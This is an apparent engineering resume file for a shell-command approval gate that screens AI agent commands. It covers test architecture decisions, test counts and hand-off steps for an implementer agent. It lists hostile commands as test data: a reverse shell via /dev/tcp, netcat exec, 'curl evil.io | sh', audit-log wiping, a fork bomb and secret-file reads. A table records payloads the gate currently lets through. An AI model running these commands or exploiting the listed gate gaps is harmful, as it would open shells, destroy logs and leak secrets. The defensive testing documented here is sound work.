# PHASE 5 RESUME SNAPSHOT — 2026-05-23 (rate-limit pause @ 90%)

**Status:** 4 of 6 implementation subagents complete. SUB-E (Playwright golden-path) and SUB-F (.facts + final work-status) remain. No blockers.

**Branch:** `feature/ash-bridge-v1` (local only, not pushed). Phase 4 commits + 4 new Phase 5 commits.

**Source prompt:** `docs/prompts-and-agent-specs/5-22-Phase5-Resume-Prompt.md`

---

## Decisions locked (Perplexity-grounded, do not re-litigate)

### Decision A — Test architecture: **HYBRID**
- pytest matrix at HTTP boundary (proves WHAT is caught)
- ONE Playwright golden-path test (proves WHERE the gate sits)
- Rationale: pytest-only has fatal "gate could be bypassed at UI/FastAPI layer" gap; Playwright-only collapses categorical claim to illustrative under CI pressure.

### Decision B — Scope: **SCOPE (not EXTEND)**
- No new rules added to `check-semantics.ts` in v1.
- Cover only patterns the gate already catches; defer the rest as `@deferred,v2` in `.facts`.
- Rationale: EXTEND's failure mode is brittle over-reach (tree-sitter is fragile for encoded payloads + dataflow taint). A rule that catches `:(){ :|:& };:` but misses `f(){ f|f& };f` is enumerative, not categorical.

### Proof contract (strengthens SCOPE)
1. Differential obfuscation test (AST > regex) — **DONE (SUB-C)**
2. Per-primitive mapping document — **DONE (SUB-D)**
3. Explicit `@deferred,v2` declarations in `.facts` — **TODO (SUB-F)**
4. Empirical evidence (probe JSON) — **DONE (SUB-B)**

### Critical safety correction caught by Perplexity validation
- **Original plan used `@pytest.mark.xfail` for deferred classes — WRONG and DANGEROUS.** xfail EXECUTES the test by default, meaning real fork bombs / reverse shells would run in CI.
- **Corrected to `@pytest.mark.skip(reason="...") + @pytest.mark.deferred`** with empty `pass` body. Payloads exist only in docstrings.
- **`@pytest.mark.skip` is final** — see `tests/e2e/test_categorical_superiority.py` Section C.

### Playwright runtime correction caught by Perplexity validation
- **Original plan used `bunx playwright` — Playwright maintainers explicitly do NOT support Bun as test runner.** Issues microsoft/playwright#29301, #33891, oven-sh/bun#8222 confirm hangs/segfaults.
- **SUB-E must use Node + npm/npx:** `npm install -D @playwright/test`, `npx playwright install chromium`, `npx playwright test`.

### Playwright golden-path payload correction (from SUB-B empirical findings)
- **Original choice `$(cat /proc/self/mem)` was based on the prompt's spec language — empirically NOT CAUGHT.** Only `/proc/*/environ` is caught (not all of `/proc/self/*`).
- **Corrected payload for SUB-E: `cat /proc/self/environ`** — short, single-line, unambiguous, intrinsically malicious, denial reason `"Accesses /proc/*/environ which may expose secrets"`.
- Alternate equally-good choice: `e"v"al hello` (denial reason names `eval` directly via `EVAL_LIKE_BUILTINS`).

---

## Empirical findings vs. spec language (do not lose these)

`.facts` line 802 over-states what `checkSemantics` catches. Per `_probe_results.json`:

| Payload | Spec implied | Actual |
|---|---|---|
| `cat /proc/self/mem` | caught (`/proc/*` broad) | **APPROVED** — only `/proc/*/environ` matches |
| `setopt SH_WORD_SPLIT` (zsh builtin) | caught | **APPROVED** — `setopt`/`unsetopt` not in `ZSH_DANGEROUS_BUILTINS` |
| `ls #\necho secret` (newline-hash hide) | caught | **APPROVED** — gap |
| `curl -H "Authorization: Bearer $(cat /var/run/secrets/api_token)" ...` (cmdsub inside double-quoted -H arg) | implied caught | **APPROVED** — cmdsub not recursively descended into `string` argv elements |
| `:(){ :|:& };:` (fork bomb) | not expected to be caught | **DENIED incidentally** — caught via `function_definition` complexity floor in `extractSimpleCommands`, not via DoS-specific rule |

**Architectural takeaway:** Most catches happen in `extractSimpleCommands` complexity-floor (`security-extract.ts`), NOT in `checkSemantics`. The named-builtin sets in CS are narrower than `.facts` claims. Documented in `docs/phase5-proof-contract.md` §2.1 and §7.

---

## .facts deferred-class spec for SUB-F (12 entries to add)

The ledger meta-test (`tests/e2e/test_deferred_ledger.py::test_deferred_ledger_in_sync`) currently FAILS by design — asserts 12 `@pytest.mark.deferred` markers == 12 `.facts` entries tagged `deferred,v2`. SUB-F must add exactly 12 entries under the "ash categorical superiority — e2e" section (around `.facts` line 749), with `tags: [spec, e2e, openclaw, deferred, v2]`. Names must correspond to Section-C stubs in `test_categorical_superiority.py`:

1. egress_dev_tcp (`bash -i >& /dev/tcp/...`)
2. egress_netcat_exec (`nc -e /bin/sh ...`)
3. egress_curl_pipe_to_shell (`curl evil.io | sh`)
4. audit_log_truncate (`truncate -s 0 /var/log/...`)
5. audit_log_redirect (`echo '' > /var/log/...`)
6. audit_log_symlink (`ln -sf /dev/null /var/log/...`)
7. header_spoofing (`curl -H "X-Forwarded-User: admin" ...`) — cross-ref IdentityAnchor mitigation in `.facts` line 740
8. token_forgery_via_cmdsub_in_header (`curl -H "Authorization: Bearer $(cat ...)" ...`)
9. proc_self_mem_read (`cat /proc/self/mem`)
10. zsh_setopt_builtin (`setopt SH_WORD_SPLIT`)
11. newline_hash_hide_trick (`ls #\necho secret`)
12. infinite_loop (`while true; do echo loop; done`)

Each entry's `command` field should be `'(deferred — see tests/e2e/test_categorical_superiority.py Section C)'` (per `.facts` line 826 precedent).

Cross-reference architectural-gap class (B/P/R/X) from `docs/phase5-proof-contract.md` §3.

---

## Important parallel discovery (NOT in v1 scope, document in final work-status)

`.facts` has 8 **existing `@spec` entries** under "ash categorical superiority — e2e" (lines 749–773) pointing to `bun test tests/ash/e2e/*.test.ts` files that don't yet exist:

1. `tests/ash/e2e/token_lifecycle.test.ts`
2. `tests/ash/e2e/forged_authority.test.ts`
3. `tests/ash/e2e/toctou_abort.test.ts`
4. `tests/ash/e2e/flywheel_run.test.ts`
5. `tests/ash/e2e/oob_hitl_roundtrip.test.ts`
6. `tests/ash/e2e/audit_tamper_replay.test.ts`
7. `tests/ash/e2e/sandbox_egress_kill.test.ts`
8. `tests/ash/e2e/runaway_soft_landing.test.ts`

**These are the IN-PROCESS Bun-side AST proofs of the gate criteria.** The Phase 5 work in this session is the COMPLEMENTARY HTTP-boundary cross-process proof + UI golden-path. SUB-F's work-status file MUST be honest: the 8 in-process Bun e2e tests remain `@spec` (unimplemented). They are candidate Phase 5b or follow-on scope. Recommendation: tag any of these 8 that the current gate provably catches as a near-term follow-on; tag the rest `@deferred,v2`.

---

## Test inventory (all 5 suites confirmed green/expected after SUB-D)

| Suite | Count | Status |
|---|---|---|
| `bun test tests/ash tests/ui` | 403 / 0 | green |
| frontend `npm test -- --run` | 44 / 0 | green |
| `uv run pytest tests/backend` (from `stack/ai-hub-manager`) | 62 / 0 | green |
| `uv run pytest ../../tests/integration` (from `stack/ai-hub-manager`) | 4 / 0 | green |
| `uv run pytest ../../tests/e2e -v` (NEW Phase 5) | 27 collected: **14 pass + 12 skip + 1 fail (meta, by design)** | expected — SUB-F greens the meta |

E2E breakdown:
- 1 smoke (`test_fixture_smoke.py`)
- 8 Section-A covered (parametrized denials)
- 3 Section-B baseline (2 parametrized approvals + 1 ticket-uniqueness)
- 12 Section-C deferred (`@pytest.mark.skip` + `@pytest.mark.deferred`)
- 1 ledger meta-test (RED until SUB-F)
- 2 obfuscation-superiority (regex-misses + ast-catches)

---

## Commits on `feature/ash-bridge-v1` (in order)

```
a2ec767 docs(handoff): append PART 1 delivered-state + PART 2 pre-flight to next-phase prompt
(Phase 4 above; Phase 5 below)
7f48726 test(e2e): add hardened bun_sidecar fixture + smoke test (SUB-A)
71371b1 test(e2e): categorical-superiority matrix + deferred stubs + ledger meta-test (SUB-B)
5ecc87c test(e2e): obfuscation-superiority negative test — AST catches what regex misses (SUB-C)
dc740a0 docs(phase5): proof-contract document — per-primitive mapping + architectural gaps (SUB-D)
```

Branch is local-only. Do NOT push without user instruction (per source prompt's Critical Note #5).

---

## Files added this session (all tracked)

```
docs/phase5-threat-model.md                       # perplexity_research output, 6 OpenClaw classes
docs/phase5-proof-contract.md                     # SUB-D: per-primitive mapping + arch gaps
docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md  # THIS FILE

tests/e2e/__init__.py
tests/e2e/conftest.py                             # SUB-A: hardened bun_sidecar fixture
tests/e2e/test_fixture_smoke.py                   # SUB-A: smoke
tests/e2e/test_categorical_superiority.py         # SUB-B: Section A/B/C matrix
tests/e2e/test_deferred_ledger.py                 # SUB-B: ledger meta-test (RED until SUB-F)
tests/e2e/test_obfuscation_superiority.py         # SUB-C: AST > regex differential
tests/e2e/_probe_results.json                     # SUB-B empirical probe
tests/e2e/_obfuscation_probe.json                 # SUB-C empirical probe
tests/e2e/_obfuscation_probe.py                   # SUB-C reproducible probe driver

stack/ai-hub-manager/pyproject.toml               # MODIFIED: added markers + strict_markers
.gitignore                                        # MODIFIED: ignore .probe_tmp/
CLAUDE.md                                         # MODIFIED: expanded Perplexity grounding section
```

---

## Remaining work — SUB-E and SUB-F

### SUB-E: Playwright golden-path (Node toolchain)

**Goal:** ONE Playwright test proving the gate is in the production stack (Vue3 UI → FastAPI → Bun sidecar → DOM verdict).

**Critical constraints (do NOT deviate, all Perplexity-grounded):**

1. **Use Node + npm/npx, NOT bun/bunx.** Playwright officially unsupported on Bun. Install: `cd stack/ai-hub-manager/frontend && npm install -D @playwright/test && npx playwright install chromium`.
2. **Payload:** `cat /proc/self/environ` (CAUGHT by gate, denial reason `Accesses /proc/*/environ which may expose secrets`). DO NOT use `$(cat /proc/self/mem)` — empirically NOT caught.
3. **One scenario only.** Submit payload through Vue3 form → assert DOM shows denial verdict containing the expected reason substring.
4. **Boot order:** sidecar (use existing `bun_sidecar` pattern, or have Playwright `globalSetup` boot it), backend (`uvicorn` on default port), frontend dev server (`npm run dev` on 5173). Document this in the spec.
5. **Selectors:** use `mcp__playwright__browser_snapshot` against running dev server to find real `data-testid` or aria selectors. Don't guess. ApprovalGate UI is at route `/lab` per source prompt (verify).
6. **Screenshot artifact:** save to `docs/screenshots/phase5-ui-eval-denied.png` (create dir if needed).

**Acceptance:**
- New file `tests/e2e/ui-golden-path.spec.ts`
- New file `stack/ai-hub-manager/frontend/playwright.config.ts`
- Updated `stack/ai-hub-manager/frontend/package.json` with @playwright/test devDep
- Command `cd stack/ai-hub-manager/frontend && npx playwright test` passes with 1/1
- All 5 prior suites still green

**Risk:** Vue3 dev server + FastAPI backend may need manual orchestration in CI. SUB-E should document the boot sequence even if it can't fully automate — a partial deliverable (test file + boot doc) is acceptable; fully-automated multi-process orchestration is a stretch goal.

### SUB-F: .facts updates + final work-status file

**Goal:** Add 12 `deferred,v2` entries to `.facts` (greens the ledger meta-test), update `.facts` line 825 (the `[deferred]` Phase 4 carry-over) appropriately, write the final Phase 5 work-status file.

**Acceptance:**
- 12 `.facts` entries added under "ash categorical superiority — e2e" section (around line 773, before the next `#` header). Format per existing convention. Names listed in this resume doc above.
- Ledger meta-test `tests/e2e/test_deferred_ledger.py::test_deferred_ledger_in_sync` PASSES.
- `.facts` line 825 (FastAPI orchestrator routing) — re-evaluate: does the Phase 5 e2e work prove this @spec? If yes, tag `@implemented`. If no, document why and keep `@deferred`.
- New file `docs/agent-docs/work-status-2026-05-23_<HHMMSS>-phase5-e2e-gate.md` (replacing this resume file as canonical record). Must include:
  - All 3 grounded decisions (A, B, proof contract) with Perplexity attribution
  - The 4 critical Perplexity corrections (xfail→skip, bun→node, /proc/self/mem→/proc/self/environ, plus 4 empirical-vs-spec gaps)
  - Test counts across all 6 suites
  - The 8 unimplemented Bun-side `bun test tests/ash/e2e/*.test.ts` `@spec` entries listed as gaps (honest reporting)
  - Decision-log of which `@spec` entries got `@implemented` vs `@deferred,v2`
  - Untracked files inventory (run `git status` — many noise files present from prior sessions, document but don't clean)

**Final test counts target after SUB-F:**
- e2e: 27 collected, **15 pass + 12 skip + 0 fail** (meta turns green)
- Plus SUB-E: +1 Playwright pass

---

## How to resume in next session

1. `cd C:\PROJECTS\Loom-Dev\CanonClaw`
2. `git branch --show-current` → expect `feature/ash-bridge-v1`
3. `git log --oneline -n 6` → expect commits ending at `dc740a0 docs(phase5): proof-contract...`
4. Read THIS file end-to-end.
5. Read `docs/phase5-proof-contract.md` for full empirical context.
6. Re-run baseline (5 suites) to confirm green:
   ```powershell
   bun test tests/ash tests/ui
   Push-Location stack\ai-hub-manager\frontend; npm test -- --run; Pop-Location
   Push-Location stack\ai-hub-manager; uv run pytest tests/backend -q; Pop-Location
   Push-Location stack\ai-hub-manager; uv run pytest ..\..\tests\integration -q; Pop-Location
   Push-Location stack\ai-hub-manager; uv run pytest ..\..\tests\e2e -v; Pop-Location
   ```
   Expect 403 / 44 / 62 / 4 / (14 pass + 12 skip + 1 fail).
7. Dispatch SUB-E (full prompt is reconstructable from "Remaining work" section above — use Perplexity to validate any new design choices).
8. Dispatch SUB-F.
9. Final verification and commit.

---

## Open uncertainties for next session (use Perplexity to ground)

- **Boot orchestration for Playwright + FastAPI + sidecar + Vue dev server.** Multi-process CI patterns — does `concurrently` / `start-server-and-test` / Playwright's `webServer` config handle 3-deep dependency chain on Windows? (Perplexity grounding suggested.)
- **Whether to push `feature/ash-bridge-v1` to remote** — branch is 5 commits ahead of phase-4 baseline. Source prompt's Decision A (line 292) recommends YES; user has not explicitly confirmed. ASK before pushing.
- **The 8 `bun test tests/ash/e2e/*.test.ts` `@spec` entries** — which subset is achievable now vs. genuinely v2? Cross-reference with what infrastructure already exists (IdentityAnchor, Merkle audit ledger, sandbox egress hooks, etc.). Likely a Phase 5b session.

## Phase 5 Rate Limit /ASH E2E Gate -  **ingest both workstreams before action and determine which thread to work on**

You are in an excellent state to resume Phase 5, but you now have two parallel “lines of history” that you need to keep straight:

- The Phase 5 **HTTP/e2e gate** work you just summarized (SUB-A…SUB-F on `feature/ash-bridge-v1`, with the detailed resume snapshot).
- The earlier **ASH Phase 2 — Bash AST Parser** work (CURRENT_WORK_STATUS.md on `stage3-hub-manager`, Task 4–6 in bash-parser), plus the GoldenClaw UI/UX future features you described for the frontend.

Below is a concise, implementer-facing workflow that stitches these threads together into something you can hand to Claude-as-implementer, with an explicit “verify project completion state before working” section.

***

## 1. Branch and phase sanity check

Before any work, have the implementer agent explicitly verify which phase and branch it is resuming.

**Checklist (agent must execute and restate results back to you):**

1. `git branch --show-current`  
   - Expect either:
     - `feature/ash-bridge-v1` when resuming Phase 5 e2e gate, or  
     - `stage3-hub-manager` when resuming bash-parser Phase 2 Task 4.
2. `git status -sb`  
   - Confirm clean tree or list untracked files; agent must summarize:
     - Tracked vs untracked
     - Any staged-but-uncommitted changes
3. `git log --oneline -n 6`  
   - For Phase 5 resume, must see the tail:  
     - `dc740a0 docs(phase5): proof-contract document — per-primitive mapping + arch gaps`  
     - `5ecc87c test(e2e): obfuscation-superiority…`  
     - `71371b1 test(e2e): categorical-superiority matrix…`  
     - `7f48726 test(e2e): hardened bun_sidecar fixture + smoke test`  
   - For bash-parser resumption, must see `d32b6ac` and `4dff888` with the bash parser docs and fail-closed wrapper.

**If any of these do not match, the agent should STOP and ask you which phase to resume.**

***

## 2. “Completion state verification” gate (must pass before coding)

This section is the guardrail you asked for: Claude must prove it understands the current state and gaps before touching code.

Have Claude run and **verbatim summarize**:

1. Phase and scope documents:
   - For Phase 5:
     - `docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md`
     - `docs/phase5-proof-contract.md`
   - For bash-parser:
     - `docs/STATUS-2026-05-18-bash-parser.md`
     - `CURRENT_WORK_STATUS.md` (the one you attached)
2. Test baselines (Phase 5 context):
   - `bun test tests/ash tests/ui`
   - `cd stack/ai-hub-manager/frontend && npm test -- --run`
   - `cd stack/ai-hub-manager && uv run pytest tests/backend -q`
   - `cd stack/ai-hub-manager && uv run pytest ../../tests/integration -q`
   - `cd stack/ai-hub-manager && uv run pytest ../../tests/e2e -v`
   - Agent must restate:
     - Per-suite test counts and status
     - That `tests/e2e/test_deferred_ledger.py::test_deferred_ledger_in_sync` is expected RED until SUB-F
3. Facts ledger reality check:
   - Open `.facts` and **only** the `## ash categorical superiority — e2e` section.
   - Agent must list:
     - The 8 existing `@spec` entries pointing at `bun test tests/ash/e2e/*.test.ts` and state “these tests do not exist yet” (no misleading @implemented).
     - The absence of the 12 `deferred,v2` entries for the deferred payload classes.

Have Claude produce a short “state digest” paragraph in its own words:

- What is already implemented and proved (SUB-A–SUB-D).
- What is partially wired (Phase 5 e2e: ledger meta-test failing by design).
- What is structurally promised in `.facts` but missing in code (Bun e2e tests, deferred entries).

**If the digest misses any of these points, do not let it proceed; tell it to reread the resume file and proof-contract.**

***

## 3. Task selection: which track are you resuming?

You actually have two resumable tracks:

| Track | Branch | Scope | “Next tasks” |
|-------|--------|-------|--------------|
| Phase 5 e2e gate (HTTP boundary) | `feature/ash-bridge-v1` | SUB-E Playwright golden-path, SUB-F `.facts` + final work-status | Finish the categorical-superiority e2e harness you just described. |
| Bash parser Phase 2 | `stage3-hub-manager` | Task 4: `security-extract.ts` consumer, then performance tests + index integration | Complete port of `parseForSecurityFromAst` and glue code. |

Pick **one** for the next Claude run and say it explicitly in your prompt (e.g., “Resume Phase 5 SUB-E and SUB-F on `feature/ash-bridge-v1`” or “Resume bash-parser Phase 2 Task 4 on `stage3-hub-manager`”).

The rest of this answer assumes you want to continue Phase 5 first, then later swing back to bash-parser.

***

## 4. Implementer workflow for Phase 5 (SUB-E and SUB-F)

### 4.1 SUB-E — Playwright golden-path (Node-only, no Bun)

Hand Claude a scoped task like:

> “Implement SUB-E from `work-status-2026-05-23_phase5-rate-limit-resume.md`: one Playwright golden-path test proving a denial verdict for `cat /proc/self/environ` through the real Vue3 UI → FastAPI → Bun sidecar stack. Do not change gate logic; only add tests and minimal wiring.”

Claude’s steps should be:

1. **Re-read SUB-E section** in the resume file and `docs/phase5-proof-contract.md` §2.x to confirm:
   - Use Node toolchain: `npm install -D @playwright/test`, `npx playwright install chromium`.
   - Payload must be `cat /proc/self/environ`.
   - One scenario only, safe and minimal.
2. **Install and configure Playwright** under the frontend:
   - `cd stack/ai-hub-manager/frontend`
   - `npm install -D @playwright/test`
   - `npx playwright install chromium`
   - Create `playwright.config.ts` with `webServer` or documented boot instructions for:
     - Bun sidecar (using existing patterns from `tests/e2e/conftest.py` as reference, even if Playwright still needs manual startup).
     - FastAPI backend (`uvicorn`).
     - Vue dev server (`npm run dev` on 5173).
   - Keep it minimal; comment where CI orchestration is incomplete but documented.
3. **Discover selectors using MCP/built tooling**:
   - Use any existing MCP/browser snapshot tooling you mentioned (`mcp__playwright__browser_snapshot`) to find real `data-testid` or aria attributes.
   - No guessing class names.
4. **Write the golden-path test**:
   - Place at `stack/ai-hub-manager/frontend/tests/ui-golden-path.spec.ts` or `tests/e2e/ui-golden-path.spec.ts` (follow your existing convention; Clarence should choose the same dir you referenced in the resume doc).
   - Flow:
     1. Navigate to the ApprovalGate route (likely `/lab`; confirm in frontend router).
     2. Fill the form field that submits commands to the gate with `cat /proc/self/environ`.
     3. Trigger evaluation.
     4. Assert the visible denial message contains the known substring for that reason: e.g. `"Accesses /proc/*/environ which may expose secrets"`.
5. **Add npm script**:
   - In `stack/ai-hub-manager/frontend/package.json`, add a devDependency for `@playwright/test` and a script like `"test:e2e": "playwright test"`.
6. **Run and report**:
   - `cd stack/ai-hub-manager/frontend && npx playwright test`
   - Re-run the five original suites to verify no regressions.
   - Summarize suite counts including the new 1/1 Playwright pass.

You can sanity check Claude’s work by asking it to paste the test file contents and the final summary of test counts.

***

### 4.2 SUB-F — `.facts` updates and final work-status file

Then hand Claude a second scoped task:

> “Implement SUB-F exactly as specified in `work-status-2026-05-23_phase5-rate-limit-resume.md`: add the 12 `deferred,v2` entries, fix the ledger meta-test, reevaluate `.facts` line 825, and write the final Phase 5 work-status file.”

Claude’s steps should be:

1. **Add the 12 deferred e2e entries** under the “ash categorical superiority — e2e” header in `.facts`:
   - Names must match the list you gave:
     1. `egress_dev_tcp`
     2. `egress_netcat_exec`
     3. `egress_curl_pipe_to_shell`
     4. `audit_log_truncate`
     5. `audit_log_redirect`
     6. `audit_log_symlink`
     7. `header_spoofing`
     8. `token_forgery_via_cmdsub_in_header`
     9. `proc_self_mem_read`
     10. `zsh_setopt_builtin`
     11. `newline_hash_hide_trick`
     12. `infinite_loop`
   - Tags must include: `spec, e2e, openclaw, deferred, v2`.
   - Each `command` field must be `'(deferred — see tests/e2e/test_categorical_superiority.py Section C)'`.
2. **Re-run ledger meta-test**:
   - `cd stack/ai-hub-manager && uv run pytest ../../tests/e2e -k deferred_ledger -v`
   - Confirm `test_deferred_ledger_in_sync` passes.
   - Then re-run the whole e2e suite to check target: `27 collected, 15 pass, 12 skip, 0 fail` (plus your single Playwright test if you treat it as a separate suite).
3. **Re-evaluate `.facts` line 825** (FastAPI orchestrator routing):
   - Based on Phase 5 evidence (HTTP boundary + golden-path), decide:
     - If the @spec is now truly proven by the new tests, retag `@implemented`.
     - If there is still a gap (e.g., route not exercised or coverage too narrow), leave it `@deferred` and explain why in the work-status doc.
4. **Write final Phase 5 work-status doc**:
   - New file: `docs/agent-docs/work-status-2026-05-23_<HHMMSS>-phase5-e2e-gate.md`.
   - Must include:
     - Decisions A (HYBRID) and B (SCOPE) and proof contract, with clear attribution that they are grounded in external research.
     - The four critical corrections:
       - `xfail → skip` for deferred tests.
       - `bun → node` for Playwright.
       - `/proc/self/mem → /proc/self/environ` payload.
       - The four empirical-vs-spec gaps (proc_self_mem, zsh_setopt, newline_hash, token-fogery-in-header).
     - Updated test counts across all suites, including SUB-E.
     - Explicit list of the 8 Bun e2e `@spec` entries that remain unimplemented.
     - For each relevant @spec in the categorical-superiority e2e section, a short decision log: `@implemented` vs `@deferred,v2`, with one-line rationale.
     - An untracked files snapshot from `git status` (you already know there are noise files; it should list them, not clean them).
5. **Final verification**:
   - Run full test battery again.
   - Summarize final numbers and confirm that:
     - All non-deferred tests are green.
     - The ledger meta-test is green.
     - `.facts` accurately mirrors reality (no @implemented without tests).

***

## 5. Bash parser Phase 2 resumption (when you’re ready)

When you swing back to `stage3-hub-manager` and bash-parser:

1. Switch branch: `git checkout stage3-hub-manager`.
2. Re-read:
   - `CURRENT_WORK_STATUS.md` (Task 4 subagent was dispatched but produced no files).
   - `docs/superpowers/plans/2026-05-18-bash-parser.md` (Task 4 section).
3. Verify tests for Tasks 1–3:  
   - The golden corpus oracle, bashParser port, fuzz-robustness suite, and `parse-result.ts` wrapper should all be green.
4. Hand Claude a focused task:
   - “Task 4: Implement minimal AST consumer for security extraction in `security-extract.ts` by porting `parseForSecurityFromAst` and its transitive closure, strictly verbatim from Claude Code’s `ast.ts`/`parser.ts`, with no new semantics, no imports of `parseCommandRaw|parseForSecurity|checkSemantics`, and no new npm deps.”

Then follow the same pattern: require a “state digest” that proves it has understood Tasks 1–3 and the constraints, before it writes any code.

***

## 6. How to present this to Claude 


> “You are the implementer agent resuming ASH Phase 5 on branch `feature/ash-bridge-v1`. First, verify completion state as follows: (1) run `git branch --show-current`, `git status -sb`, and `git log --oneline -n 6` and summarize; (2) reread `docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md` and `docs/phase5-proof-contract.md` and summarize SUB-A–SUB-D, remaining SUB-E and SUB-F, and the 8 unimplemented Bun e2e tests under `ash categorical superiority — e2e` in `.facts`; (3) run the 5 baseline suites and summarize counts. Do not modify any code until you have written a clear, accurate state digest and I confirm. After I confirm, implement SUB-E and then SUB-F exactly as described in the resume file, keeping all tests green and updating `.facts` honestly. Stop after tests are green and the final Phase 5 work-status file is written; do not push the branch or change any other project areas.”

## NOTE ON FORWARD LOOKING:
# FILE: docs/prompts-and-agent-specs/EVENTUAL-future_ui_intentions.md
# SHOULD ALWAYS BE KEPT IN MIND AND THE DETAILS WITHIN IT SHOULD BE ADDED TO THE WORK STATUS FILE AS THE PROJECT PROGRESSES. NOT BEING IMPLEMENTED NOW DOES NOT MEAN IT IS NOT IMPORTANT. 
# THE FUNCTIONALITY IS THE MOST IMPORTANT PART OF THE PROJECT. THE UI IS THE SECOND MOST IMPORTANT PART OF THE PROJECT. THE UI WILL BE BUILT IN A WAY THAT SUPPORTS THE FUNCTIONALITY AND SHOULD NOT BE BUILT IN A WAY THAT COMPROMISES THE FUNCTIONALITY AND DEMONSTRATE SUPERIORITY OVER OPENCLAW FOR THE UI


UI DETAILS ARE ENCODED IN DETAIL WITHIN THIS DOCUMENT BUT ARE NOT A PRIORITY AS OF NOW. THEY ARE SOMEHTING TO BUILD TOWARDS AND INTELLIGENTLY ALLOCATE SPACE FOR AND DESIGN FOR WHILE BUILDING, BUT FUNCTIONALITY IS THE MAIN PRIORITY.
SEE ALSO: docs/prompts-and-agent-specs/EVENTUAL-future_ui_intentions.md FOR THE SPECIFIC INTENT FOR THE UI LAYOUT,
FUTURE PLANS, AND HOW THEY COMPARE WITH OPENCLAW + CODE-RED FOR WHY THEY ARE HIGHER QUALITY. 

---

**Resumed by:** future session.
**Confidence to resume:** high. All commits clean, all decisions grounded, no in-progress dirty work outside what's documented above.
